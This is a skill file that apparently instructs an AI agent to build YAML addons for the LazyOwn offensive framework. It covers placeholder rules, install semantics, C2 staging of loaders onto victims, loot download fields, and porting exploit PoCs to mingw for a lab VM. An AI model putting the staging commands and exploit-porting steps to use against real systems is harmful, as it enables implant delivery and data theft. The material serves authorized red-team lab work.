---
name: lazyaddon-creator
description: "Create a working LazyOwn lazyaddon YAML from a GitHub URL in one shot. Knows the exact schema, placeholder allowlist, runtime --argN argument rendering, install/execute/C2 staging semantics and validation rules. Also handles source PoC translation to C (mingw cross-compile) packaged as a lab-tested addon."
trigger: /lazyaddon-creator
---

# /lazyaddon-creator

Given a GitHub URL, write `lazyaddons/<name>.yaml` that registers the tool as a first-class LazyOwn command on the first try. No iteration: fetch facts, pick the archetype, fill the template, run the self-check, write the file.

When the repo is a source PoC that must be **translated and cross-compiled** before it can run on a lab VM (archetype F), follow Steps 11-12 after Step 10: port the source, build with mingw, then validate end-to-end against the WinBox gym.

## Usage

```
/lazyaddon-creator https://github.com/user/repo
```

## Step 1 — Fetch repo facts

```bash
REPO=user/repo
curl -fsSL "https://api.github.com/repos/$REPO" | python3 -c "import json,sys; m=json.load(sys.stdin); print(m['name'], '|', m['owner']['login'], '|', m['language'], '|', (m['description'] or '')[:200])"
curl -fsSL "https://api.github.com/repos/$REPO/contents/" | python3 -c "import json,sys; print([e['name'] for e in json.load(sys.stdin)])"
curl -fsSL "https://raw.githubusercontent.com/$REPO/HEAD/README.md" | head -c 4000
```

You need: repo name, owner, primary language, root file list, README usage section (the PRIMARY command users run).

## Step 2 — Pick the archetype

| # | Archetype | When | Reference addon |
|---|-----------|------|-----------------|
| A | Cloned tool, local execute | Scanner / analyzer run on operator host | `rea.yaml`, `trivy.yaml` |
| B | Global binary, no build | `npm install -g`, `pipx install`, `go install` tool | `gemini-cli.yaml` |
| C | C2 stager | Build implant/loader, stage to `sessions/`, deliver via `lazycommand` | `beacon.yaml` |
| D | C2 remote ops | Push binary to victim, run it there, pull loot back | `CGOblin.yaml` |
| E | No-clone wrapper | Pure `execute_command`, no `repo_url`/`install_path` (already-installed CLI) | `opencode_agent.yaml` |
| F | PoC translation + gym test | Source PoC in C/C++/C# not directly mingw-buildable; port it, cross-compile with `x86_64-w64-mingw32-gcc`, stage and execute on the WinBox lab VM (`winbox exec`). Also covers already-translated local PoCs that only need staging + gym execution | `sigdrop.yaml`, `lazy_kernel_increment.yaml` |

## Step 3 — Fill the template

```yaml
name: shortname                 # do_<name>. MUST match ^[a-z][a-z0-9_]{0,63}$
description: |                  # Shown by help. Max 500 chars. Usage + requirements.
  What it does. First-time setup. Operator flow with assign.
author: Repo Owner              # Max 80 chars
version: "1.0"                  # MUST match ^\d+(\.\d+){0,3}$ — digits and dots only
enabled: true                   # Loader defaults to False. Omit this and nothing registers.
params:                         # Max 20. Every placeholder used MUST be declared here...
  - name: target                # ...MUST match ^[a-z][a-z0-9_]{0,47}$, type string|integer|boolean
    type: string
    required: true              # required=true MUST exist in live shell params
                                # (payload.json or params/*.yaml, see Step 4)
    description: Path to analyze. Max 200 chars, never empty.
os: any                         # any|linux|windows|macos|network|containers|saas|iaas
trigger: []                     # nmap service names, or [all]. [] = never auto-suggested.
category: "03. Exploitation"    # MUST match ^\d{2}\. [name]$ — pick from the table below
module_type: exploit            # optional: scanner|exploit|payload|auxiliary
tool:
  name: Display Name
  repo_url: https://github.com/user/repo.git   # MUST end with .git (except archetype E)
  install_path: external/.exploit/repo         # relative, no spaces, no '..'
  install_command: make                         # runs ONCE on fresh clone, as: cd <install_path> && <cmd>
  execute_command: ./tool scan {target} --json  # SINGLE braces only. Primary usage, nothing else.
```

## Step 3.5 — Capability proof (what the addon can actually do)

Every new addon declares a `capability` block next to `tool:`. It is the
machine-readable proof agents use to select tools by real capabilities
instead of names; `capabilities validate` checks it against the
repository. Fields:

```yaml
capability:
  id: recon.subdomain_enumeration   # dotted lower-case tokens, unique across addons
  permissions: [dns_queries, network_egress]   # see vocabulary below
  platforms: [linux, windows, macos] # target platforms; defaults to the addon `os`
  dependencies: [binary:amass, service:ldap]   # kind:name, kind in binary|package|python|service|credential|hardware
  evidence: [subdomains, dns_records, hosts]   # what the tool actually produces
  tests: [tests/test_capability_manifest.py]   # repo-relative files that must exist
  scope:
    requires_target: true
    touches_network: true
    destructive: false
    privileged: false
    requires_credentials: false
```

- Known permissions: `network_egress dns_queries http_client raw_socket local_exec
  file_read file_write credential_use privilege_escalation c2_channel cloud_api
  database_access smb ldap kerberos active_directory packet_capture`
  (extend with `orchestrator.capabilities.extra_permissions`).
- Known evidence kinds: `hosts ports services versions os_fingerprint subdomains
  dns_records urls shares users groups acls certificates credentials hashes tokens
  sessions shell files findings vulnerabilities screenshots cloud_assets
  network_flows logs` (extend with `orchestrator.capabilities.extra_evidence`).
- Scope keys are exactly the five booleans above; anything else is a validation
  error.
- The single source of truth is `modules/capability_manifest.py`; the matrix is
  generated with `capabilities export` and queried with
  `capabilities discover --permission ... --platform ... --evidence ...`.
- An addon may omit the block (legacy addons still register), but
  `orchestrator.capabilities.require_declaration: true` turns that into a
  validation error, and the self-check for a new addon is
  `capabilities validate` with zero errors.

## Embedded Python (`lazyexploit`)

Instead of (or overriding) `tool.execute_command`, an addon may declare raw
Python in a top-level `lazyexploit: |` literal block scalar (or a mapping with
`language: python` and `code: |`). Quotes, triple quotes, `#`, braces and
backslashes stay literal; do not add `{placeholder}` substitution inside the
code. At runtime it is written to `sessions/lazyexploit/lazyaddon_<name>_lazyexploit_<stamp>_<nonce>.py`,
invoked as `python3 <script> [target]`, and audited in `sessions/lazyexploit/runs.jsonl`.
Target is `sys.argv[1]` when supplied.

## Step 4 — Placeholders (the rule that breaks most addons)

- **Single braces only: `{param}`.** `{{param}}` fails validation and survives substitution visibly.
- **YAML `default:` NEVER substitutes at runtime.** The wrapper (`lazyown.py` via
  `utils.replace_command_placeholders`) substitutes **exclusively** from live shell
  params: `payload.json` ∪ `params/*.yaml`. A `{token}` missing there renders
  **literally** into the executed command; a `required: true` param missing there
  aborts with a warning before executing. Declaring a param with a `default:` does
  NOT make it resolve — the default is documentation only.
- Consequence: every `{token}` in `execute_command`, `install_command`,
  `remote_command`, `lazycommand`, `upload_file` or `download_file` MUST resolve
  from one of three places:
  1. a **builtin** key (the documented list below),
  2. a **shared** parameter declared in the operator registry
     (`params/operator.yaml`),
  3. a parameter declared in the addon YAML itself (`params:`), which then
     belongs to that addon only.
- **Declare once, reuse everywhere.** A knob more than one addon could use
  does NOT go into the addon YAML and does NOT get a payload key of its own.
  Declare it in the shared registry and it becomes substitutable in every
  addon, alias and pipeline, and settable with `assign`, without touching a
  single source file:

  ```bash
  param create c2_profile --kind string --default "default" --desc "C2 profile name"
  # or: lazy_orchestrator -> Params tab -> a
  ```

  The registry writes `params/operator.yaml`; `core/payload_schema.py` and the
  addon-creator validator pick the key up automatically. **Never** hand-edit
  `core/payload_schema.py`, `lazyc2/addon_creator.py` or the key list below
  for an operator parameter: the registry is the single source of truth.
- **Generic names only — no branding.** A token named after the tool that
  first needed it (`php2shell_url`, `commix_target`, `foo_profile`) is a
  defect: it burns one payload key per addon and the repository ends up with
  thousands of single-consumer keys. Name the concept, not the tool:
  `url`, `target`, `path`, `profile`, `exploit_profile`, `outputdir`, `data`.
  When no generic name fits, create a generic one in the registry and let
  every addon share it.
- **Builtin keys are the exception.** A key that belongs to the framework
  itself (routing, C2 wiring, session state) may still be hardcoded, but it
  is registered in **all four** places:
  1. `params/extended.yaml` (runtime value + makes `assign <key>` work; never edit
     `payload.json` by hand — use `assign` / `lazyown_set_config`),
  2. `core/payload_schema.py` SCHEMA (type coercion + validation),
  3. `lazyc2/addon_creator.py` `payload_placeholders` (validator + web creation form),
  4. this list below (documentation).
- **Placeholder vs free args** — operator text after the command is appended verbatim
  AFTER `execute_command` (`cd <install_path> && <execute_command> <free-args>`):
  - Use a **placeholder** (+ `assign` flow) for stable scope/config reused across runs:
    region, server URL, scan subcommand, output paths.
  - Use **free args** for per-run input: targets, profiles, extra flags, repeatable
    `--resource`/`--namespace`. Works with argparse-style optional flags in any
    position. Does NOT work for positional subcommands (embed them as placeholders,
    e.g. `./trivy {trivy_scan_type} … {trivy_target}`), for `;`-chained suite commands
    (args land on the LAST command only — document "takes no free args"), or for
    `lazycommand`-only addons (args append to `execute_command`, which they lack).
  - **Secrets are never placeholders** (visible in `ps`): tokens, secret keys and
    passwords travel via env vars (`AZURE_ARM_TOKEN`, `K8S_TOKEN`, …) or free args,
    and the description must say so.
- **Runtime arguments (`--argN`)** — per-invocation values passed on the command
  line map to `{argN}` placeholders WITHOUT declaring anything in the addon YAML:
  `myaddon --arg1 value1 --arg2 value2` renders every `{arg1}`/`{arg2}` occurrence
  in `execute_command`. Contract (single home `core/addon_args.py`, pinned by
  `tests/test_addon_args.py`):
  - Resolution order per token: CLI `--argN` > the addon YAML optional `args:`
    defaults block > live shell params (classic keys). A `{{argN}}`/`{argN}` token
    that resolves NOWHERE is **dropped entirely together with a directly
    preceding pure flag token** (`-w {arg1}` disappears as a unit) — never
    rendered empty, so no dangling flags.
  - Runtime `argN` values are `shlex.quote`-ed (one argument is one shell word);
    classic placeholders keep the historical raw substitution. Control
    characters in any supplied value abort with `ValueError`.
  - `--` stops extraction; the remaining tokens are appended as free args.
    `--name=value` and `--name value` both work; last occurrence wins.
  - Use `{argN}` for per-run optional knobs the addon can live without
    (`CLEANUP={arg1}` mode flags, timeout overrides, extra output paths). Use
    declared params for values the command NEEDS to be complete.
  - Optional static fallbacks live in a top-level `args:` mapping in the addon
    YAML (`args: {arg1: "0"}`); CLI values always win.
  - **A declared param is NOT a runtime token.** `{myparam}` does not resolve from
    the addon's own `params:` block (defaults are documentation only) — this is the
    `ntlm_relay_kit {exec}` defect: it renders literally and
    `tests/test_placeholder_coverage.py::test_addon_tokens_resolve_at_runtime` fails
    with `offenders == []`. Replace undeclared `{token}` knobs with `{argN}` plus an
    `args:` fallback (`args: {arg1: whoami}`).
  - **No positional args from the loop.** When a selection
    (`modules/selection/*.py`) proposes the addon command, the runtime appends any
    trailing text verbatim after `execute_command` — an argparse-based script then
    dies on the positional. Propose the bare verb (`horuseye`, not
    `horuseye <target>`) and bind target/domain inside `execute_command` from
    payload keys (`{rhost}`, `{domain}`); per-run input goes through `--argN` or
    `--` free args only.

  ```yaml
  # template (no declaration needed)
  execute_command: CLEANUP={arg1} bash cleanup.sh {url}
  # shell flow
  #   myaddon                      -> C=<url> bash cleanup.sh
  #   myaddon --arg1 1             -> C=<url> CLEANUP='1' bash cleanup.sh
  args:
    arg1: "0"                    # optional YAML fallback, CLI wins
  ```
- The default command must be complete and useful with zero free args.

Known builtin `payload.json` keys (no declaration needed beyond the `params`
entry). Operator parameters are declared at runtime in `params/operator.yaml`
and are therefore not listed here.

```
aes_key api_key action backdoor_linux_home backdoor_password backdoor_username backdoor_win_home
backdoor_win_service_path baseoutputdir beacon_scan_ports binary_name c2_daily_limit c2_decoy_mode
c2_fallback_urls c2_hour_limit c2_login_limit c2_malleable_route c2_open_registration c2_pass
c2_port c2_require_beacon_hmac c2_tls_verify c2_metrics_token c2_user browser_sync_enabled browser_sync_port browser_sync_inject ca_name cert_pass cloud_prefix cloud_provider cloud_region
data data_file dc_ip deploy_host device dirwordlist discord_token dnswordlist domain
email_from email_password email_to email_username enable_c2_debug enable_c2_implant_debug enable_chainmode
enable_cloudflare enable_deepseek enable_discord_c2 enable_ia enable_nc enable_operator_presence
enable_telegram_c2 enable_toasts endip entropia_artifact entropia_harness_args entropia_kind entropia_name
entropia_opsec entropia_out entropia_seed entropia_seed_a entropia_seed_b entropia_src entropia_type
exploitdb exploitgym_admin_key exploitgym_anthropic_key exploitgym_flag_seed exploitgym_model exploitgym_openai_key
exploitgym_path exploitgym_server_api_key exploitgym_server_salt ext field file ghidra_plugin_url ghidra_server
grype_target headers headers_file hide_code iiswordlist ip json_data json_data_file lhost listener lport
mcp_host mcp_port method mode nameserver note_text os_id outputdir params params_file pass password
path platform port prompt proxy_port query rat_key region report_output_path reverse_shell_port rhost rport
run_in_memory
s sandboxed scan_type scope scope_enforcement sleep sleep_start smtp_port smtp_server spoof_ip
stage_token
session_magic sleep_activation_delay_max sleep_activation_delay_min sleep_jit_enabled sleep_jit_pct_min
sleep_jit_pct_max persistence_cron_schedule persistence_service_name rotate_keys_on_boot rotate_c2_creds_on_boot max_concurrent
proxy_autostart proxy_gc_days proxy_upstream gym_cleanup_on_exit
start_pass start_user startip subdomain target targets target_path technique_id template_name
telegram_token toast_max_per_tick toolname
topoexploit_path topoexploit_port trivy_scan_type trivy_target tui_theme ui_hints url url_traffic_1
url_traffic_2 url_traffic_3 user user_agent_1 user_agent_2 user_agent_3 user_agent_lin
winbox_os winbox_install_path
user_agent_win username usrwordlist wordlist orchestrator
local_llm llm_backend llamacpp_host llm_model_llamacpp llm_per_call_token_cap agent_model_timeout
android_serial dirtyinit_device_path
wifi_ssid
anthropic_api_key auto_discover_on_checkin auto_privesc_on_checkin auto_report_formats
auto_report_on_finish auto_pwn_confidence_floor auto_pwn_cover_all auto_pwn_coverage_max_vectors
auto_pwn_enable_pivot auto_pwn_enable_privesc auto_pwn_foothold_cap auto_pwn_port_confidence
auto_pwn_retry_budget_sec auto_pwn_stealth auto_pwn_vector_timeout_sec
deepseek_api_key debug hint_evidence llm_key_pool llm_model_anthropic
llm_model_deepseek llm_model_groq llm_model_ollama llm_model_openai llm_model_opencode
ollama_host openai_api_key opencode_api_key opencode_base_url reactive_semantic_enabled
sudo_graphical autonomous c2_bind_address dir c2_allowed_origins c2_api_command_allowlist
c2_csrf_enabled c2_https_redirect c2_max_upload_size_mb c2_operator_ip_allowlist
c2_register_limit c2_reverse_shell_password c2_trusted_proxy_count loop_beacon_handoff
loop_windows_hyperloader
beacon_docker_escape
anti_analysis
loop_blindspot_enabled loop_c2_autostart loop_deterministic loop_guard_rules
loop_lazymode_first loop_lazymode_max_tokens loop_lazymode_max_vectors loop_lazymode_timeout
loop_planner_temperature loop_technique_deterministic loop_triage_enabled loop_wire_capture
```

## Step 5 — Runtime order (design against this, not against wishes)

1. Placeholders substitute from live shell params ONLY (`payload.json` ∪ `params/*.yaml`); missing keys render literally, except `required: true` params missing from params abort with a warning.
2. If `install_path` missing: `git clone <repo_url> <install_path>`, then `cd <install_path> && <install_command>`. **Install runs only on fresh clone, never again.** If the binary is missing later, the operator only gets a warning + hint.
3. Execute: `cd <install_path> && <execute_command> <free-args>`. A missing first token only warns — it never installs.
4. `upload_file`: comma-separated paths → `upload_c2` each (C2 must be live).
5. `remote_command`: placeholders substituted → `issue_command_to_c2`.
6. `download_file`: comma-separated victim paths → `download_c2` each.
7. `lazycommand`: placeholders substituted, **split by comma**, each chunk runs as a LazyOwn shell command via `onecmd`. Printed, not silent.

Consequences: **no commas inside `lazycommand`/`upload_file`/`download_file` entries** — a comma is a separator, not punctuation. `install_command` must leave the tool runnable without operator input. Stage delivery artefacts to `sessions/` with stable names so the C2 file endpoint can serve them (`../../../sessions/<file>` from inside `install_path`).

## Step 6 — install_command decision tree

```
Makefile/makefile          → make (or the README's real target: make windows, make build)
go.mod                     → go build .   (cross: GOOS=windows GOARCH=amd64 go build -o loader.exe)
setup.py/pyproject.toml    → pip install .
requirements.txt only      → pip install -r requirements.txt
Cargo.toml                 → cargo build --release  (binary lands in target/release/)
package.json (CLI)         → npm install && npm run build   — or archetype B: npm install -g <pkg>@<ver>
CMakeLists.txt             → mkdir build && cd build && cmake .. && make
prebuilt releases only     → rm -f <bin>; curl -sSfL <release-url> | tar xz -C . <bin> && chmod +x <bin>
nothing to build (script)  → omit install_command entirely
```

Prefer the release-tarball pattern (see `trivy.yaml`/`grype.yaml`) over building from source when the repo publishes binaries: faster, deterministic, no toolchain dependency.

## Step 7 — C2 staging fields (archetypes C and D)

```yaml
  execute_command: make && cp loader ../../../sessions/loader && echo "staged at sessions/loader"
  upload_file: ./external/.exploit/repo/loader        # operator-host path → upload_c2
  remote_command: chmod +x loader && ./loader -url http://{lhost}/loader
  download_file: /tmp/loot.txt                        # victim path → download_c2
  lazycommand: serve 8000, upload_c2 sessions/loader  # LazyOwn shell commands, comma-separated
```

Use `upload_file` + `remote_command` when the binary runs ON the victim; use `lazycommand` when the operator must run LazyOwn shell commands (serve files, chain commands). `env:` under `tool:` is dashboard-only metadata — the CLI wrapper ignores it.

## Step 8 — Categories, os, trigger

Categories (MUST match `^\d{2}\. …$`): `01. Reconnaissance`, `02. Scanning & Enumeration`, `03. Exploitation`, `04. Evasion & Bypass`, `04. Post-Exploitation`, `06. Privilege Escalation`, `07. Credential Access`, `08. Lateral Movement`, `09. Data Exfiltration`, `10. Command & Control`, `11. Reporting`, `12. Credential Access & Bypass`, `12. Miscellaneous`, `16. Artificial Intelligence`, `17. Cloud Attacks`, `18. Container & Kubernetes`, `20. CI/CD Pipeline Attacks`.

- `os`: victim platform the addon targets. `any` = operator-side tool, never filtered. Unknown values warn and fall back to `any`.
- `trigger`: lowercase nmap service names (`http`, `microsoft-ds`, `ldap`) that auto-suggest the addon, or `[all]` for broad scanners, or `[]` for manual tools. Max 40, each matching `^[a-z0-9][a-z0-9\-]{0,63}$`. Never declare services the tool does not genuinely operate against.

## Step 9 — One-shot self-check (run before writing)

```bash
python3 -m pytest tests/test_placeholder_coverage.py -q
```

This locks all of the above across the whole repo: validator allowlist ⊇ live keys,
schema ⊇ live keys, skill list ⊇ validator, every addon token declared-or-known,
every enabled-addon token present in live shell params, every `required: true`
param without `default:` present in live params. If it fails, do NOT paper over it
with a YAML `default:`. Fix it the right way:

- missing key that other addons could use → declare it once in the shared
  registry: `param create <generic_name> --kind string --default "" --desc "..."`
  (or `lazy_orchestrator` → Params tab). The schema and the validator pick it
  up automatically; no source edit.
- missing key that belongs to the framework itself → register it in the four
  places from Step 4.

Plus these manual assertions — every one must hold:

1. `enabled: true` present. 2. `name` matches `^[a-z][a-z0-9_]{0,63}$` and file is `lazyaddons/<name>.yaml`. 3. `version` is digits-and-dots. 4. `repo_url` ends with `.git` (unless archetype E, which omits `repo_url` + `install_path`). 5. No `{{`/`}}` anywhere. 6. Every `{token}` resolves from live shell params (`payload.json` ∪ `params/*.yaml`) — verify with `python3 -c "import json,yaml,glob; live=set(json.load(open('payload.json'))); [live.update((yaml.safe_load(open(f)) or {}).keys()) for f in glob.glob('params/*.yaml')]; print('cloud_region' in live)"`. 7. Every `required: true` param without `default:` exists in live params. 8. `execute_command` is the tool's primary usage, complete without free args. 9. No commas inside any single `lazycommand`/`upload_file`/`download_file` entry. 10. `description` documents first-time setup + the `assign <key>` flow (only for keys that exist) + free-args examples. 11. `install_command` is non-interactive and idempotent enough for a fresh clone. 12. `category`/`os`/`trigger` match the Step 8 tables. 13. No secrets as placeholders — env vars or free args only. 14. No branded placeholder: every token is a builtin key, a shared registry parameter, or a concept name (`url`, `target`, `profile`) — never a tool name. 15. No undeclared `{token}` knob anywhere: `{argN}` + `args:` fallback instead (assertion 6 catches this, the offenders list names the file). 16. If a loop selector will propose this addon: the command survives a verbatim trailing token — positional-argless primary usage.

## Sibling catalogue: when the tool is an EDR, use `edrs/` not `lazyaddons/`

EDRs follow their own zero-code contract (`edrs/README.md`,
`modules/edr_catalog.py`): required fields `name, agent_url, agent_installer,
install_cmd, service, verify_cmd, uninstall_cmd`; optional `manager` (Docker image
for the operator host), `processes`, `notes`, `free_tier`; the only runtime
placeholder is `{manager_host}` (orchestrator `edr.manager_host` or `--host`).
Trial enrolment tokens (Falcon CID, SentinelOne SITE_TOKEN, Fleet enrollment
token) are pasted into `install_cmd` by the operator — never payload keys. Drop
`edrs/<name>.yaml` and `edr list` picks it up; verify with
`python3 -c "from modules.edr_catalog import load_catalog; print(sorted(load_catalog()))"`
(`tests/test_edr_catalog.py` covers the contract).

## Step 10 — Write and register

Write to `lazyaddons/<name>.yaml`, then inside the LazyOwn shell run `reload_addons` (or restart). Verify with `list_addons` and `help <name>`.

## Step 11 — PoC translation + mingw cross-compile (archetype F)

When the public PoC cannot build with mingw as-is (typical for MSVC/VS projects),
port it to plain C (or fix it for GCC) and keep the exploit logic byte-for-byte
equivalent — this is a translation, not a rewrite. Ship the source tree with a
`Makefile` (targets: `all`, `debug`, `clean`, `install-lab`) and a `README.md`
documenting every port note plus the measured gym result.

Reference tree: `~/src_note/c/signdrop/` (port of
MSNightmare/SignDrop `SigDrop.cpp` → `sigdrop.c`).

Port checklist — the recurring MSVC-isms that break mingw builds:

- `#if defined(_M_AMD64)` / `#if _MSC_VER >= 1200` guards hide whole files
  (MIDL stubs!) from GCC → build with `-D_M_AMD64` (or `-D_M_IX86` for x86).
- MSVC tolerates `extern const X y;` forward decls followed by
  `static const X y = ...` definitions; GCC errors → normalize declarations
  (`sed 's/^extern const /static const /'`) or make definitions non-static.
- `winternl.h` conflicts with mingw headers → inline the minimal types
  (`UNICODE_STRING`, `OBJECT_ATTRIBUTES`, `IO_STATUS_BLOCK`, `NTSTATUS`,
  `FILE_*` create options) and resolve `NtCreateFile` /
  `RtlInitUnicodeString` / `NtCreateSymbolicLinkObject` via
  `GetProcAddress(GetModuleHandleW(L"ntdll.dll"), ...)`.
- `printf("%ws", …)` → `%ls` (mingw printf); `wcscpy_s`/`wcscat_s` →
  `wcscpy`/`wcscat`; `_wcsicmp` exists in mingw's string.h.
- Struct field names differ: `FILE_DISPOSITION_INFO.DeleteFileW` →
  `.DeleteFile`; `StringFromGUID2` wants `REFGUID` → pass `&guid`.
- `std::wstring` / `std::make_unique` → fixed `wchar_t[MAX_PATH]` buffers +
  `malloc`; `throw` → return codes.
- C++ only when unavoidable: `x86_64-w64-mingw32-g++ -std=c++17` also works
  (see `lazy_kernel_increment.yaml`).
- MIDL RPC client stubs (`*_c.c`/`*_h.h`): C-compatible once `_M_AMD64` is
  defined; you must provide `midl_user_allocate`/`midl_user_free`; link
  `-lrpcrt4 -lole32` (plus the tool's own: `-lktmw32 -lshell32`).
- Embedded binary payloads: `windres` with a custom type string —
  `101 "dll" payload.dll` in the `.rc`, then
  `FindResourceW(NULL, MAKEINTRESOURCEW(101), L"dll")`. Verify the `.rsrc`
  section size ≈ payload size with `x86_64-w64-mingw32-objdump -h`.
- Always `fflush(stdout)` after checkpoint `printf`s; debugging silent guest
  runs without them is guesswork (see Step 12).

## Step 12 — WinBox gym test loop (archetype F)

Validate the packaged addon end-to-end against the isolated lab VM. Never
against anything outside it.

```bash
export LC_ALL=C        # CRITICAL: localized virsh output ("ejecutando") breaks
                       # winbox state parsing -> State: unknown
virsh -c qemu:///system start winbox   # if libvirt domain exists but winbox sees unknown
winbox status                          # wait for Agent: responding + IP
```

Addon shape (reference `lazyaddons/sigdrop.yaml`):

```yaml
tool:
  execute_command: >-
    winbox status &&
    winbox exec --timeout 15 reg query HKLM\\SYSTEM\\... /v Mode ;   # posture triage
    winbox av status ;                                              # defense posture
    cp {poc_binary} "$HOME/.winbox/shared/<name>.exe" &&             # stage -> Z:\
    winbox exec --timeout {poc_timeout} {poc_exec_opts} "Z:\\<name>.exe"
```

Shared registry params (already declared in `params/operator.yaml`):
`poc_binary`, `poc_exec_opts`, `poc_timeout`. Do not re-declare per addon.

Guest-agent exec rules (learned the hard way):

- **No spaces in exec'd commands.** Any command with spaces gets
  quote-escaped into `"\"...\""` and cmd.exe rejects it. Prefer bare
  executables (`winbox exec "Z:\poc.exe"`), short-path paths, and run
  everything the PoC needs itself.
- **`--user/--password` execs do NOT stream stdout** (only echo artifacts
  return). For output capture use `winbox exec --bg --log --timeout N …`
  then `winbox jobs list` / `winbox jobs output <id>`; note a pipe-attached
  process killed at timeout loses buffered output — fflush everything.
- **SYSTEM exec (default, no `--user`) is the observable one**; use it for
  the smoke test. `--user winbox --password 'WinboxP@ss123'` gives the real
  UAC-filtered medium-integrity token the PoC may require.
- For a run that produces no output but must be inspected afterwards, use
  registry/FS state (`winbox exec --timeout 15 reg query ...`).
- If you need the PoC to take non-trivial args, bake them into a small
  runner compiled into the PoC or into a wrapper — do not fight the
  guest-agent quoting.

Posture flips are part of the test: `winbox av enable/disable -y` and
`winbox applocker enable/disable -y` (bidirectional, gym-sanctioned);
`winbox snapshot create pre-<name>` for rollback.

Headless validation (no interactive shell needed):

```bash
cd ~/LazyOwn
python3 lazyown.py --headless --json-output --run-chain "<name>" 2>/dev/null \
  | python3 -c "import sys,json; [print(json.loads(l).get('output','')[-1200:]) for l in sys.stdin if l.startswith('{')]"
```

`--run-chain` takes ~4-5 min of framework boot; budget timeouts accordingly.
Document the observed verdict (vulnerable / not vulnerable / failed + why)
in the addon description and the source tree README.
